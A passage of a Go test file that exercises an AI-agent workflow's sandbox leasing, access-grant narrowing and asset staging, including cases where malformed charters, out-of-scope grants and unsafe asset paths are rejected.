				admitPapers, stagedOn("sb-1", paperPath, papersScope), "prepare sb-1", "release sb-1",
				"release sb-2", stagedOn("sb-3", paperPath, papersScope), "prepare sb-3", "release sb-3",
			},
			unheard: grantMarks,
		},
		{
			name: "success - a relet whose staging fails retryably sleeps, its note naming the asset alone, not the error",
			warm: true,
			edit: func(op *testOperant) { placing(op); stepsPrepare(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:        time.Hour,
			deniedAt:     2,
			deniedCause:  sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			fetchFailsAt: 2,
			fetchErr:     temporal.NewApplicationError("store unreachable for "+papersName, "Unavailable"),
			again:        2 * time.Hour,
			wantWarned:   []string{"the Operant did not place an asset asset 1 error", "store unreachable for " + papersName},
			wantSaid:     map[int][]string{1: {slept("asset 1 was not placed")}},
			notSaid:      "was not placed:",
			wantWakes:    []string{"new"},
			wantRelets:   2,
			wantResult:   &operantv1.Result{Quit: "second"},
			unheard:      grantMarks,
		},
		{
			name: "success - a relet whose staging the provider refuses naming a recorded scope sleeps, its note naming the asset alone, not the refusal",
			warm: true,
			edit: func(op *testOperant) { placing(op); stepsPrepare(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:        time.Hour,
			deniedAt:     2,
			deniedCause:  sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			fetchFailsAt: 2,
			fetchErr:     temporal.NewNonRetryableApplicationError("nothing under "+pushScope, "CODE_NOT_FOUND", nil),
			again:        2 * time.Hour,
			wantSaid:     map[int][]string{1: {slept("asset 1 was not placed")}},
			notSaid:      "was not placed:",
			wantWakes:    []string{"new"},
			wantRelets:   2,
			wantResult:   &operantv1.Result{Quit: "second"},
			unheard:      grantMarks,
		},
		{
			name: "success - a one-shot Operant whose relet's staging fails relets on its backoff",
			edit: func(op *testOperant) { placing(op); afterQuit(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "make build"}`)),
				reply("", call("q", "quit", `{"reason": "second"}`)),
			},
			toolsMock:    closesOnBuild(1),
			fetchFailsAt: 2,
			wantRelets:   2,
			wantLost:     1,
			wantResult:   &operantv1.Result{Quit: "second"},
			wantSteps:    []string{admitPapers, stagedOn("sb-1", paperPath, papersScope), "release sb-2", stagedOn("sb-3", paperPath, papersScope), `after "second" on sb-3 at 1m0s`, "release sb-3"},
			wantComplete: true,
			unheard:      grantMarks,
		},
		{
			name:          "success - a lease lost during staging cuts it short, as during Prepare, and the next Message stages a new sandbox",
			edit:          func(op *testOperant) { placing(op); stepsPrepare(op) },
			fetchClosesAt: 1,
			after:         time.Hour,
			replies:       []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "second"}`))},
			wantSaid:      map[int][]string{0: {"This is a new sandbox", cutShort + "sandbox lease denied: sandbox closed", "Message from alice:\nonce more"}},
			wantRelets:    1,
			wantLost:      1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{admitPapers, stagedOn("sb-2", paperPath, papersScope), "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a run resumed holding a grant and its lease admits again at its start, and stages nothing",
			edit: dataKinds(data.Kind{Name: papersKind, Needs: needs, Provider: fake{admits: true}}),
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[GrantKey] = wrapped(papersGrant)
				return r
			}(),
			replies:           []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:        &operantv1.Result{Quit: "done"},
			wantLeaseRequests: 1,
			wantAdmits:        1,
			wantSteps:         []string{admitPapers, "release sb-1"},
		},
		{
			name: "success - a run resumed holding a grant renews its lease while an Admit that outlasts the renewal runs",
			edit: dataKinds(data.Kind{Name: papersKind, Needs: needs, Provider: fake{slow: time.Hour}}),
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[GrantKey] = wrapped(papersGrant)
				return r
			}(),
			stepRequests: true,
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:   &operantv1.Result{Quit: "done"},
			wantSteps:    []string{admitPapers, "lease sb-1", "admitted", "release sb-1"},
		},
		{
			name: "error - a run resumed holding a grant whose kind the running definition provides none for fails",
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[GrantKey] = wrapped(papersGrant)
				return r
			}(),
			// The run fails before renewing the lease it resumed with, which it releases.
			extraReleases: 1,
			wantErrType:   NoProviderType,
			wantErrText:   "a kind the grant holds has no provider",
		},
		{
			name:        "error - a provider's Admit that refuses fails the run before its Request, its text withheld",
			edit:        providing(granting([]grant.Set{papers}, paper), fake{refuses: true}),
			wantErrType: AdmitFailedType,
			wantErrText: "the grant was not admitted",
			wantSteps:   []string{admitPapers},
		},
		{
			name: "success - kinds are visited in the order the recorded grant first names them, and a kind no asset names asks for no Needs",
			edit: func(op *testOperant) {
				placing(op)
				op.Grants = append(op.Grants, grant.Set{Name: "notes", Access: []grant.Access{{Kind: "notes", Scope: "notes/*", Level: grant.Read, Deliver: grant.Placed}}})
				op.Data = []data.Kind{{Name: "notes", Needs: "notes", Provider: fake{}}, op.Data[0]}
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:   &operantv1.Result{Quit: "done"},
			wantToolsets: [][]string{{"command", needs}},
			wantSteps:    []string{admitPapers, "admit notes/*", stagedOn("sb-1", paperPath, papersScope), "release sb-1"},
		},
		{
			name:         "success - a kind granted by custody alone is staged, offered and asked for nothing",
			edit:         granting([]grant.Set{{Name: papersName, Access: papers.Access[1:]}}),
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:   &operantv1.Result{Quit: "done"},
			wantToolsets: [][]string{{"command"}},
			wantSteps:    []string{"release sb-1"},
		},
	}
	// narrowedGrant is what narrowedDelivery records: narrowed under papers and wide, askNarrow under asking, schemas dropped.
	narrowedGrant := &operantv1.Grant{
		Sets: []*operantv1.Set{
			{Name: papersName, Access: []*operantv1.Access{{Kind: papersKind, Scope: narrowScope, Level: operantv1.Level_LEVEL_READ, Deliver: operantv1.Deliver_DELIVER_PLACED}}},
			{Name: wideName, Access: []*operantv1.Access{{Kind: papersKind, Scope: narrowScope, Level: operantv1.Level_LEVEL_READ, Deliver: operantv1.Deliver_DELIVER_PLACED}}},
			{Name: "asking", Access: []*operantv1.Access{{Kind: papersKind, Scope: askedScope, Level: operantv1.Level_LEVEL_READ, Deliver: operantv1.Deliver_DELIVER_ON_REQUEST}}},
		},
		Assets: []*operantv1.Asset{{Set: papersName, Kind: papersKind, Ref: narrowRef, Path: paperPath}},
	}
	narrowedDelivery := func(op *testOperant) {
		narrowingTo(granting([]grant.Set{papers, wide, schemas, asking}, narrowedAsset), narrowed, askNarrow)(op)
		stepsOf(op)
	}
	tests = append(tests,
		testCase{
			name:         "success - a Narrow's Access is recorded under each set containing it, by its provider's Contains or by equality, a set containing none dropped, custody it does not return dropped; GetGrant, the Session, grant.Of, Admit, Tools and Stage each see only it, and no model call reads any mark",
			edit:         narrowedDelivery,
			stepRequests: true,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "lookup", `{}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantToolsets:    [][]string{{"command", "lookup", needs}},
			wantToolsRead:   []grant.Access{askNarrow},
			wantGrant:       narrowedGrant,
			wantResume:      func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, narrowedGrant) },
			wantSteps: []string{
				"admit " + strings.Join([]string{narrowScope, narrowScope, askedScope}, ","), "request sb-1", "lease sb-1",
				stagedOn("sb-1", paperPath, narrowScope), "prepare reads " + strings.Join([]string{narrowScope, narrowScope, askedScope}, ",") + " over fix #7", "release sb-1",
			},
			unheard: grantMarks,
		},
		testCase{
			name:        "error - an asset its set holds but the narrowing does not fails its staging, naming the provider's refusal",
			edit:        narrowingTo(placing, narrowed),
			wantErrType: StagingFailedType,
			wantErrText: "asset 1 was not placed: the ref is outside its set's scope",
			wantSteps:   []string{"admit " + narrowScope, "release sb-1"},
		},
		testCase{
			name:       "success - an Access Narrow returns twice is recorded once in each set",
			edit:       narrowingTo(granting([]grant.Set{papers}, narrowedAsset), narrowed, narrowed),
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant:  &operantv1.Grant{Sets: narrowedGrant.GetSets()[:1], Assets: narrowedGrant.GetAssets()},
			wantSteps:  []string{"admit " + narrowScope, stagedOn("sb-1", paperPath, narrowScope), "release sb-1"},
		},
		testCase{
			name:            "success - a Narrow returning its Grants' Access records what no Narrow records",
			edit:            verbatim(placing),
			replies:         []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantGrant:       papersGrant,
		},
		testCase{
			name:       "success - a Narrow returning nothing holds nothing, so the run admits, stages and offers nothing",
			edit:       narrowingTo(providing(granting([]grant.Set{papers, asking}), fake{})),
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant:  &operantv1.Grant{},
			wantSteps:  []string{"release sb-1"},
			wantResume: func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, nil) },
		},
		testCase{
			name:       "success - a Narrow and a Place each read a copy of the Charter of their own: neither's edit reaches the other, nor the run's",
			charter:    `{"scope": "repos"}`,
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			edit: func(op *testOperant) {
				placing(op)
				stepsOf(op)
				op.Narrow = func(c *agentv1.Task) []grant.Access {
					steps = append(steps, "narrow reads "+c.GetScope())
					c.Scope = "edited by Narrow"
					return papers.Access
				}
				op.Place = func(c *agentv1.Task) []data.Asset {
					steps = append(steps, "place reads "+c.GetScope())
					c.Scope = "edited by Place"
					return []data.Asset{paper}
				}
			},
			wantSteps: []string{"narrow reads repos", "place reads repos", admitPapers, stagedOn("sb-1", paperPath, papersScope), "prepare reads " + papersScope + "," + pushScope + " over repos", "release sb-1"},
		},
		testCase{
			name:       "success - a Charter naming a repository records that one, within the sub's sets",
			charter:    `{"scope": "b"}`,
			edit:       narrowing,
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant: &operantv1.Grant{Sets: []*operantv1.Set{{Name: reposName, Access: []*operantv1.Access{
				{Kind: papersKind, Scope: reposRoot + "b", Level: operantv1.Level_LEVEL_READ, Deliver: operantv1.Deliver_DELIVER_PLACED},
			}}}},
			unheard: []string{reposName, reposRoot, papersKind},
		},
		testCase{
			name:        "error - a Charter naming a repository outside the sub's sets fails its start as BadCharter, naming no scope",
			charter:     `{"scope": "elsewhere"}`,
			edit:        narrowing,
			wantErrType: "BadCharter",
			wantErrText: "narrow: access 1 is outside the sets",
			wantGrant:   &operantv1.Grant{},
			wantSteps:   []string{},
		},
		testCase{
			name: "success - a scope equal to its set's own is held on a kind whose provider has no Contains",
			edit: func(op *testOperant) {
				narrowingTo(placing, papers.Access[0])(op)
				op.Data[0].Provider = fake{}
			},
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant:  &operantv1.Grant{Sets: []*operantv1.Set{{Name: papersName, Access: papersGrant.GetSets()[0].GetAccess()[:1]}}, Assets: papersGrant.GetAssets()},
		},
	)
	// pushes holds a kind by custody alone, with no provider.
	pushes := grant.Set{Name: "pushes", Access: []grant.Access{{Kind: "git", Scope: "repos/*", Level: grant.Write, Deliver: grant.Custody}}}
	for _, refused := range []struct {
		name, why string
		edit      func(*testOperant)
	}{
		{name: "a narrowing to an Access of another kind", why: "narrow: access 2 is outside the sets", edit: narrowingTo(placing, narrowed, grant.Access{Kind: "other", Scope: papersScope, Level: grant.Read, Deliver: grant.Placed})},
		{name: "a narrowing to an Access of another level", why: "narrow: access 2 is outside the sets", edit: narrowingTo(granting([]grant.Set{papers, asking}, paper), narrowed, grant.Access{Kind: papersKind, Scope: askScope, Level: grant.Write, Deliver: grant.OnRequest})},
		{name: "a narrowing to an Access of another delivery", why: "narrow: access 2 is outside the sets", edit: narrowingTo(placing, narrowed, grant.Access{Kind: papersKind, Scope: papersScope, Level: grant.Read, Deliver: grant.OnRequest})},
		{name: "a narrowing to a scope not contained", why: "narrow: access 2 is outside the sets", edit: narrowingTo(placing, narrowed, grant.Access{Kind: papersKind, Scope: elsewhereRoot + "*", Level: grant.Read, Deliver: grant.Placed})},
		{name: "a narrowing to a scope that holds its set's own", why: "narrow: access 1 is outside the sets", edit: narrowingTo(placing, grant.Access{Kind: papersKind, Scope: "papers-*", Level: grant.Read, Deliver: grant.Placed})},
		{name: "a narrowing to an empty scope", why: "narrow: access 2 has no scope", edit: narrowingTo(placing, narrowed, grant.Access{Kind: papersKind, Level: grant.Read, Deliver: grant.Placed})},
		{name: "a narrowing to an unequal scope on a kind whose provider has no Contains", why: "narrow: access 1 is outside the sets", edit: func(op *testOperant) {
			narrowingTo(placing, narrowed)(op)
			op.Data[0].Provider = fake{}
		}},
		{name: "a narrowing to an unequal scope on a custody-only kind with no provider", why: "narrow: access 1 is outside the sets", edit: func(op *testOperant) {
			narrowingTo(granting([]grant.Set{pushes}), grant.Access{Kind: "git", Scope: "repos/a", Level: grant.Write, Deliver: grant.Custody})(op)
			op.Data = nil
		}},
		{name: "a Narrow that panics, its value left out", why: "narrow: Narrow panicked", edit: func(op *testOperant) {
			placing(op)
			op.Narrow = func(*agentv1.Task) []grant.Access { panic("narrowing " + papersScope) }
		}},
		{name: "a Contains that panics, its value left out", why: "narrow: Narrow panicked", edit: func(op *testOperant) {
			narrowingTo(placing, narrowed)(op)
			op.Data[0].Provider = container{panics: true}
		}},
		{name: "a narrowing to a scope that cannot be recorded", why: "narrow: the grant cannot be recorded: string field contains invalid UTF-8", edit: narrowingTo(placing, grant.Access{Kind: papersKind, Scope: "papers-m3e9/\xff", Level: grant.Read, Deliver: grant.Placed})},
		{name: "a Place pick in a set the narrowing dropped", why: "place: asset 1 names a set not granted", edit: narrowingTo(granting([]grant.Set{papers, schemas}, schemaAsset), narrowed)},
	} {
		tests = append(tests, testCase{
			name:        "error - " + refused.name + " fails as BadCharter before any Admit, sandbox or turn",
			edit:        refused.edit,
			wantErrType: "BadCharter",
			wantErrText: refused.why,
			wantGrant:   &operantv1.Grant{},
			wantSteps:   []string{},
		})
	}
	tests = append(tests, testCase{
		name: "success - an equal scope on a custody-only kind with no provider is held",
		edit: func(op *testOperant) {
			narrowingTo(granting([]grant.Set{pushes}), pushes.Access[0])(op)
			op.Data = nil
		},
		replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
		wantResult: &operantv1.Result{Quit: "done"},
		wantGrant: &operantv1.Grant{Sets: []*operantv1.Set{{Name: "pushes", Access: []*operantv1.Access{
			{Kind: "git", Scope: "repos/*", Level: operantv1.Level_LEVEL_WRITE, Deliver: operantv1.Deliver_DELIVER_CUSTODY},
		}}}},
	})
	for _, refused := range []struct {
		name, why string
		asset     data.Asset
	}{
		{name: "a set not granted", why: "asset 1 names a set not granted", asset: data.Asset{Set: "other", Kind: papersKind, Ref: paperRef, Path: paperPath}},
		{name: "a kind its set does not deliver placed", why: "asset 1 is of a kind its set does not deliver placed", asset: data.Asset{Set: papersName, Kind: "git", Ref: paperRef, Path: paperPath}},
		{name: "an empty ref", why: "asset 1 has no ref", asset: data.Asset{Set: papersName, Kind: papersKind, Path: paperPath}},
		{name: "an empty path", why: "asset 1 has no path", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef}},
		{name: "an absolute path", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "/work/x"}},
		{name: "a path that is not clean", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "a//b"}},
		{name: "a path ending in a slash", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "a/"}},
		{name: "a path that is not UTF-8", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "a\xff"}},
		{name: "the working directory", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "."}},
		{name: "its parent", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: ".."}},
		{name: "a path outside it", why: "asset 1 has a path that is not clean and relative", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: "../x"}},
		{name: "another asset's path", why: "asset 1 places a path that overlaps asset 1's", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: schemaPath}},
		{name: "a path under another asset's", why: "asset 1 places a path that overlaps asset 1's", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: schemaPath + "/x"}},
		{name: "a path another asset's lies under", why: "asset 1 places a path that overlaps asset 1's", asset: data.Asset{Set: papersName, Kind: papersKind, Ref: paperRef, Path: path.Dir(schemaPath)}},
	} {
		tests = append(tests, testCase{
			name:        "error - a pick of " + refused.name + " fails as BadCharter before any sandbox, with no turn",
			edit:        providing(granting([]grant.Set{papers, schemas}, schemaAsset, refused.asset), fake{}),
			wantErrType: "BadCharter",
			wantErrText: "place: " + strings.Replace(refused.why, "asset 1", "asset 2", 1),
			wantGrant:   &operantv1.Grant{},
		})
	}
	tests = append(tests, testCase{
		name: "error - a Place that panics fails as BadCharter before any sandbox, with no turn",
		edit: func(op *testOperant) {
			placing(op)
			op.Place = func(*agentv1.Task) []data.Asset { panic("no papers in " + papersScope) }
		},
		wantErrType: "BadCharter",
		wantErrText: "place: Place panicked",
		wantGrant:   &operantv1.Grant{},
	})
	for _, v := range slices.Sorted(maps.Keys(sandboxv1.DenyCause_name)) {
		cause := sandboxv1.DenyCause(v)
		tests = append(tests, testCase{
			name:        "error - a deny of cause " + cause.String() + " fails the Operant with it in the details",
			deny:        &sandboxv1.SandboxLeaseDenyInput{Cause: cause, Reason: "denied"},
			wantErrType: LeaseDeniedType,
			wantDenied:  LeaseDenied{Cause: cause},
		})
	}
	for _, cause := range []sandboxv1.DenyCause{sandboxv1.DenyCause_DENY_CAUSE_TYPE_NOT_SERVED, sandboxv1.DenyCause_DENY_CAUSE_TOOLSET_NOT_SERVED} {
		tests = append(tests, testCase{
			name:               "error - a relet denied by the orchestrator as " + cause.String() + " ends the run with its cause",
			replies:            []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "first"}`))},
			after:              time.Hour,
			requestDeniedAt:    2,
			requestDeniedCause: cause,
			wantRelets:         1,
			wantErrType:        LeaseDeniedType,
			wantDenied:         LeaseDenied{Cause: cause},
		})
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			steps, toolsRead, ofRead = nil, nil, 0
			admitted.Store(0)
			wakes := &wakeLog{}
			suite := &testsuite.WorkflowTestSuite{}
			suite.SetLogger(wakes)
			gauge := newPhaseGauge()
			suite.SetMetricsHandler(gauge)
			env := suite.NewTestWorkflowEnvironment()
			env.SetDataConverter(codec.Converter())
			env.SetStartTime(start)
			env.SetStartWorkflowOptions(client.StartWorkflowOptions{ID: workflowID})
			signals := &signalsSent{}
			env.SetWorkerOptions(worker.Options{Interceptors: []interceptor.WorkerInterceptor{signals}})

			agents := agentmocks.NewMockAgentsActivities(t)
			commands := sandboxmocks.NewMockCommandsActivities(t)
			registerModel(env, agents)
			sandboxv1.RegisterCommandsActivities(env, commands)
			fetches := 0
			sandboxv1.RegisterFetchActivity(env, func(ctx context.Context, in *sandboxv1.FetchInput) (*sandboxv1.FetchResult, error) {
				if activity.GetInfo(ctx).Attempt == 1 {
					fetches++
				}
				switch fetches {
				case tt.fetchFailsAt:
					if tt.fetchErr != nil {
						return nil, tt.fetchErr
					}
					return nil, temporal.NewNonRetryableApplicationError("no such object", "CODE_NOT_FOUND", nil)
				case tt.fetchClosesAt:
					env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
						SandboxId: strings.TrimPrefix(activity.GetInfo(ctx).TaskQueue, "sandbox-"), Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
					})
				}
				return &sandboxv1.FetchResult{Path: "/workspace/" + in.GetPath()}, nil
			})
			env.RegisterActivityWithOptions(func(context.Context, string) error {
				admitted.Add(1)
				return nil
			}, activity.RegisterOptions{Name: admitActivity})
			op := definition()
			if tt.edit != nil {
				tt.edit(&op)
			}
			Register(env, unconfigured, op)
			if tt.oldVersion {
				env.OnGetVersion(releaseChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeRelet {
				env.OnGetVersion(reletChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeLoss {
				env.OnGetVersion(lostChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeBound {
				env.OnGetVersion(boundChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeOneShot {
				env.OnGetVersion(oneShotChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeToolsets {
				env.OnGetVersion(toolsetsChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if !tt.warm {
				env.OnGetVersion(warmChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforePrepared {
				env.OnGetVersion(preparedChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforePrepareWarm {
				env.OnGetVersion(prepareChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeLedger {
				env.OnGetVersion(ledgerChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeModelCalls {
				env.OnGetVersion(modelCallsChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeGrant {
				env.OnGetVersion(grantChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}
			if tt.beforeDeliver {
				env.OnGetVersion(deliverChange, workflow.DefaultVersion, 1).Return(workflow.DefaultVersion)
			}

			var heard []*agentv1.CallModelInput
			for _, r := range tt.replies {
				agents.EXPECT().CallModel(mock.Anything, mock.Anything).Run(func(_ context.Context, in *agentv1.CallModelInput) {
					if text, ok := tt.during[len(heard)]; ok {
						env.SignalWorkflow(MessageSignalName, &operantv1.MessageInput{From: "alice", Text: text})
					}
					heard = append(heard, proto.Clone(in).(*agentv1.CallModelInput))
				}).Return(r, nil).Once()
			}
			if tt.toolsMock != nil {
				tt.toolsMock(env, commands)
			}
			// The sandbox assigned last, sb-1 for a resumed run.
			current := "sb-1"
			for command, exits := range tt.gateExits {
				for _, exit := range exits {
					commands.EXPECT().Run(mock.Anything, mock.MatchedBy(func(in *sandboxv1.RunInput) bool { return in.GetArgs().GetCommand() == command })).
						Run(func(ctx context.Context, in *sandboxv1.RunInput) {
							if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-"+current || in.GetCwd() != "" {
								t.Errorf("gate ran on %q in %q", got, in.GetCwd())
							}
						}).
						Return(&sandboxv1.RunResult{Process: command, State: &execdv1.State{Status: execdv1.Status_STATUS_EXITED, Exit: exit}, Output: fmt.Sprintf("%s: exited %d", command, exit)}, nil).Once()
				}
			}

			requests, leaseRequests, releases := 0, 0, 0
			leased := map[string]bool{}
			var toolsets [][]string
			signals.on(env, orchestratorID, sandboxv1.RequestSignalName, func(arg any) error {
				requests++
				current = fmt.Sprintf("sb-%d", requests)
				if tt.stepRequests {
					steps = append(steps, "request "+current)
				}
				req := arg.(*sandboxv1.RequestInput)
				kind := sandboxv1.Kind_KIND_UNSPECIFIED
				if op.reviews() {
					kind = sandboxv1.Kind_KIND_READ_WRITE
				}
				if req.GetRequester().GetWorkflowId() != workflowID || req.GetTypeName() != "container" || req.GetKind() != kind {
					t.Errorf("requested %v", req)
				}
				toolsets = append(toolsets, req.GetToolsets())
				assigned := current
				switch {
				case tt.deny != nil:
					env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, tt.deny)
				case requests == tt.requestDeniedAt:
					env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{Cause: tt.requestDeniedCause, Reason: "denied"})
				case tt.assignAfter[requests] > 0:
					env.RegisterDelayedCallback(func() {
						env.SignalWorkflow(sandboxv1.SandboxAssignSignalName, &sandboxv1.SandboxAssignInput{SandboxId: assigned})
					}, tt.assignAfter[requests])
				case tt.assign == "":
					env.SignalWorkflow(sandboxv1.SandboxAssignSignalName, &sandboxv1.SandboxAssignInput{SandboxId: assigned})
				}
				return nil
			}).Maybe()
			for _, id := range []string{"sb-1", "sb-2", "sb-3", "sb-4", "sb-5"} {
				signals.on(env, sandboxWorkflowID(id), sandboxv1.LeaseRequestSignalName, func(any) error {
					leased[id] = true
					if tt.stepRequests {
						steps = append(steps, "lease "+id)
					}
					switch leaseRequests++; {
					case leaseRequests == tt.goneAt:
						return &temporal.UnknownExternalWorkflowExecutionError{}
					case leaseRequests == tt.unansweredAt:
						return nil
					case leaseRequests == tt.deniedAt, tt.deniedFrom > 0 && leaseRequests >= tt.deniedFrom:
						cause := tt.deniedCause
						if cause == sandboxv1.DenyCause_DENY_CAUSE_UNSPECIFIED {
							cause = sandboxv1.DenyCause_DENY_CAUSE_LEASED
						}
						env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
							SandboxId: id, Cause: cause, Reason: "denied",
						})
						return nil
					case leaseRequests == tt.staleDenyAt:
						env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
							SandboxId: "sb-1", Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
						})
					}
					term := tt.leaseFor
					if term == 0 {
						term = 25 * time.Hour
					}
					grant := func() {
						env.SignalWorkflow(sandboxv1.SandboxLeaseGrantSignalName, &sandboxv1.SandboxLeaseGrantInput{Lease: &sandboxv1.Lease{
							SandboxId: id, TaskQueue: "sandbox-" + id, Mode: sandboxv1.Mode_MODE_WRITE,
							Expiry: timestamppb.New(env.Now().Add(term)), RenewBefore: durationpb.New(5 * time.Minute),
						}})
					}
					if after := tt.grantAfter[leaseRequests]; after > 0 {
						env.RegisterDelayedCallback(grant, after)
					} else {
						grant()
					}
					return nil
				}).Maybe()
				signals.on(env, sandboxWorkflowID(id), sandboxv1.LeaseReleaseSignalName, func(any) error {
					releases++
					steps = append(steps, "release "+id)
					return nil
				}).Maybe()
			}
			if tt.after > 0 {
				env.RegisterDelayedCallback(func() {
					env.SignalWorkflow(MessageSignalName, &operantv1.MessageInput{From: "alice", Text: "once more"})
				}, tt.after)
			}
			if tt.again > 0 {
				env.RegisterDelayedCallback(func() {
					env.SignalWorkflow(MessageSignalName, &operantv1.MessageInput{From: "alice", Text: "again"})
				}, tt.again)
			}
			if tt.cancelAfter > 0 {
				env.RegisterDelayedCallback(env.CancelWorkflow, tt.cancelAfter)
			}
			if tt.closedAt > 0 {
				env.RegisterDelayedCallback(func() {
					env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
						SandboxId: tt.closed, Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
					})
				}, tt.closedAt)
			}

			raw := charter(charterJSON)
			if tt.charter != "" {
				raw = charter(tt.charter)
			}
			args := []any{raw}
			if tt.resume != nil {
				resume, err := converter.GetDefaultDataConverter().ToPayload(tt.resume)
				if err != nil {
					t.Fatal(err)
				}
				args = append(args, converter.NewRawValue(resume))
			}
			env.ExecuteWorkflow("Test", args...)
			signals.Wait()
			err := env.GetWorkflowError()
			if tt.wantPhases != nil && !slices.Equal(gauge.rec.in, tt.wantPhases) {
				t.Errorf("the gauge reports phases %q, want %q", gauge.rec.in, tt.wantPhases)
			}
			if !gauge.ended() {
				t.Errorf("the gauge holds %v after the run, want every phase 0", gauge.rec.last)
			}
			if ofRead != 0 {
				t.Errorf("a provider's Stage or Admit read a grant through grant.Of %d times, want none", ofRead)
			}

			if tt.wantLeaseRequests != 0 && leaseRequests != tt.wantLeaseRequests {
				t.Errorf("requested the lease %d times, want %d", leaseRequests, tt.wantLeaseRequests)
			}
			wantRequests := 1 + tt.wantRelets
			if tt.resume != nil || tt.wantErrType == "BadCharter" || tt.wantErrType == AdmitFailedType {
				wantRequests = tt.wantRelets
			}
			if requests != wantRequests {
				t.Errorf("requested %d sandboxes, want %d", requests, wantRequests)
			}
			if tt.wantToolsets != nil && !slices.EqualFunc(toolsets, tt.wantToolsets, slices.Equal) {
